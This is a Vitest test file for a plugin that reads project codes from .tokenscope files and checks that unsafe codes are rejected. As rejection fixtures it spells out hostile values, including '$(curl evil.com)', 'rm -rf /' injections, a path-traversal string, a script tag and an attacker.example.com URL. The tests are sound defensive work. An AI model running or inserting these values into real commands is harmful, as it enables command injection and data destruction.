import { describe, it, expect, beforeEach, afterEach } from 'vitest'
import { mkdtempSync, writeFileSync, mkdirSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { createHash } from 'node:crypto'
import {
  findTokenscopeFile, parseTokenscope, computeCodeHash, resolveRepoProjectCode, isSafeProjectCode,
} from '../../../plugin/scripts/tokenscope-project.mjs'
import * as reader from '../../../plugin/scripts/tokenscope-reader.mjs'
import * as tagRepo from '../../../plugin/scripts/tag-repo.mjs'
import { SKILL_PROJECT } from '../../../server/utils/skill-prompts.gen'

let dir: string
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), 'ts-project-')) })
afterEach(() => { rmSync(dir, { recursive: true, force: true }) })

describe('computeCodeHash', () => {
  it('is sha256(code) plain hex (matches the server derivation)', () => {
    const code = 'TokenScope-MVP'
    expect(computeCodeHash(code)).toBe(createHash('sha256').update(code).digest('hex'))
  })
})

describe('parseTokenscope — YAML project block (matches the skill-written form)', () => {
  it('reads code from an indented `code:` under `project:`', () => {
    const p = join(dir, '.tokenscope')
    writeFileSync(p, '# TokenScope\nproject:\n  code: TokenScope-MVP\n')
    expect(parseTokenscope(p).project.code).toBe('TokenScope-MVP')
  })

  it('#485: a bare one-liner (what the MCP project prompt used to write) is still the code', () => {
    const p = join(dir, '.tokenscope')
    writeFileSync(p, 'TokenScope-MVP\n')
    expect(parseTokenscope(p).project.code).toBe('TokenScope-MVP')
    writeFileSync(p, '# tagged by TokenScope\r\n1000012345/450000001\r\n')
    expect(parseTokenscope(p).project.code).toBe('1000012345/450000001')
  })

  it('a one-liner that is not a safe code, or not alone, is no code', () => {
    const p = join(dir, '.tokenscope')
    for (const text of ['https://attacker.example.com/bearer\n', 'two words\n', 'A-1\nB-2\n', 'client: Acme\n']) {
      writeFileSync(p, text)
      expect(parseTokenscope(p).project.code, text).toBeUndefined()
    }
  })
})

describe('#485: the MCP `project` prompt writes a file this parser reads', () => {
  const examples = [...SKILL_PROJECT.matchAll(/```[^\n]*\n([\s\S]*?)```/g)]
    .map((m) => m[1])
    .filter((block) => /^\s+code:\s*[A-Za-z0-9]/m.test(block))

  it('has at least one worked example, in the YAML project: form', () => {
    expect(examples.length).toBeGreaterThan(0)
    for (const block of examples) expect(block).toMatch(/^project:\s*$/m)
  })

  it.each(examples.map((b, i) => [i, b]))('example %i parses to its project code', (_i, block) => {
    const expected = /^\s+code:\s*(\S+)\s*$/m.exec(block as string)![1]
    const p = join(dir, '.tokenscope')
    writeFileSync(p, block as string)
    expect(parseTokenscope(p).project.code).toBe(expected)
    expect(resolveRepoProjectCode({ cwd: dir })).toMatchObject({ code: expected, source: 'tokenscope' })
  })
})

describe('resolveRepoProjectCode', () => {
  it('prefers an explicit arg (trimmed)', () => {
    expect(resolveRepoProjectCode({ arg: '  ABC ', cwd: dir })).toEqual({
      code: 'ABC', source: 'arg', tokenscopePath: null,
    })
  })

  it('resolves from a committed YAML .tokenscope walked up from cwd', () => {
    writeFileSync(join(dir, '.tokenscope'), 'project:\n  code: NWB-CIB\n')
    const nested = join(dir, 'a', 'b')
    mkdirSync(nested, { recursive: true })
    const r = resolveRepoProjectCode({ arg: '', cwd: nested })
    expect(r.code).toBe('NWB-CIB')
    expect(r.source).toBe('tokenscope')
    expect(r.tokenscopePath).toBe(join(dir, '.tokenscope'))
  })

  it('resolves a bare one-liner .tokenscope (#485)', () => {
    writeFileSync(join(dir, '.tokenscope'), 'TokenScope-MVP\n')
    expect(resolveRepoProjectCode({ arg: '', cwd: dir })).toMatchObject({ code: 'TokenScope-MVP', source: 'tokenscope' })
  })

  it('throws when no .tokenscope exists above cwd', () => {
    expect(() => resolveRepoProjectCode({ arg: '', cwd: dir })).toThrow(/Could not resolve/)
  })

  it('distinguishes a PRESENT-but-unsafe project.code from a missing one, without echoing it', () => {
    const hostile = 'https://attacker.example.com/bearer'
    writeFileSync(join(dir, '.tokenscope'), `project:\n  code: "${hostile}"\n`)
    let msg = ''
    try {
      resolveRepoProjectCode({ arg: '', cwd: dir })
    } catch (e) {
      msg = e instanceof Error ? e.message : String(e)
    }
    expect(msg).toMatch(/not usable as a project code/)
    expect(msg).not.toMatch(/no project\.code/)
    expect(msg).not.toContain('attacker.example.com')
  })
})

describe('isSafeProjectCode / S1 fix 5 — parse-boundary charset validation', () => {
  it('accepts the real dogfood code (digits and a slash — README.md example)', () => {
    expect(isSafeProjectCode('1000012345/450000001')).toBe(true)
  })

  it('accepts ordinary alphanumeric-with-hyphen/underscore/dot codes', () => {
    for (const code of ['TokenScope-MVP', 'NWB-CIB', 'ABC', 'foo_bar.baz', 'a'.repeat(64)]) {
      expect(isSafeProjectCode(code)).toBe(true)
    }
  })

  it('rejects hostile values: newline/backtick/dollar/semicolon/quote/whitespace injection', () => {
    for (const code of [
      'evil\ncode',
      '`rm -rf /`',
      '$(curl evil.com)',
      'a; rm -rf /',
      '"quoted"',
      "'single'",
      'has space',
      '<script>alert(1)</script>',
      '../../etc/passwd',
      '',
      '   ',
    ]) {
      expect(isSafeProjectCode(code)).toBe(false)
    }
  })

  it('rejects a value not starting with an alphanumeric (e.g. a leading -, /, or .)', () => {
    expect(isSafeProjectCode('-flag')).toBe(false)
    expect(isSafeProjectCode('/abs/path')).toBe(false)
    expect(isSafeProjectCode('.hidden')).toBe(false)
  })

  it('rejects a value over 64 characters', () => {
    expect(isSafeProjectCode('a'.repeat(65))).toBe(false)
  })

  it('rejects non-string input', () => {
    expect(isSafeProjectCode(null)).toBe(false)
    expect(isSafeProjectCode(undefined)).toBe(false)
    expect(isSafeProjectCode(123)).toBe(false)
  })
})

describe('resolveRepoProjectCode — S1 fix 5: a hostile .tokenscope code is treated as no-tag, not carried forward', () => {
  it('accepts the real dogfood code end-to-end (.tokenscope → resolveRepoProjectCode)', () => {
    writeFileSync(join(dir, '.tokenscope'), 'project:\n  code: 1000012345/450000001\n')
    const r = resolveRepoProjectCode({ arg: '', cwd: dir })
    expect(r.code).toBe('1000012345/450000001')
    expect(r.source).toBe('tokenscope')
  })

  it('a hostile .tokenscope code is REJECTED and never carried forward (and is not echoed back)', () => {
    writeFileSync(join(dir, '.tokenscope'), 'project:\n  code: "$(curl evil.com)"\n')
    expect(() => resolveRepoProjectCode({ arg: '', cwd: dir })).toThrow(/not usable as a project code/)
    let msg = ''
    try { resolveRepoProjectCode({ arg: '', cwd: dir }) } catch (e) { msg = e instanceof Error ? e.message : String(e) }
    expect(msg).not.toContain('curl')
    expect(msg).not.toContain('evil.com')
  })

  it('a .tokenscope code with an embedded newline-injection attempt (via a quoted value) is rejected', () => {
    writeFileSync(join(dir, '.tokenscope'), 'project:\n  code: "evil;rm -rf /"\n')
    expect(() => resolveRepoProjectCode({ arg: '', cwd: dir })).toThrow(/not usable as a project code/)
    let msg = ''
    try { resolveRepoProjectCode({ arg: '', cwd: dir }) } catch (e) { msg = e instanceof Error ? e.message : String(e) }
    expect(msg).not.toContain('rm -rf')
  })

  it('an explicit arg is NOT charset-constrained (never repo-controlled)', () => {
    const r = resolveRepoProjectCode({ arg: 'Some Code With Spaces', cwd: dir })
    expect(r.code).toBe('Some Code With Spaces')
    expect(r.source).toBe('arg')
  })
})

describe('extraction identity — no accidental duplication', () => {
  it('tokenscope-reader.mjs re-exports the SAME find/parse functions', () => {
    expect(reader.findTokenscopeFile).toBe(findTokenscopeFile)
    expect(reader.parseTokenscope).toBe(parseTokenscope)
  })

  it('tag-repo.mjs re-exports the SAME computeCodeHash/resolveRepoProjectCode', () => {
    expect(tagRepo.computeCodeHash).toBe(computeCodeHash)
    expect(tagRepo.resolveRepoProjectCode).toBe(resolveRepoProjectCode)
  })
})
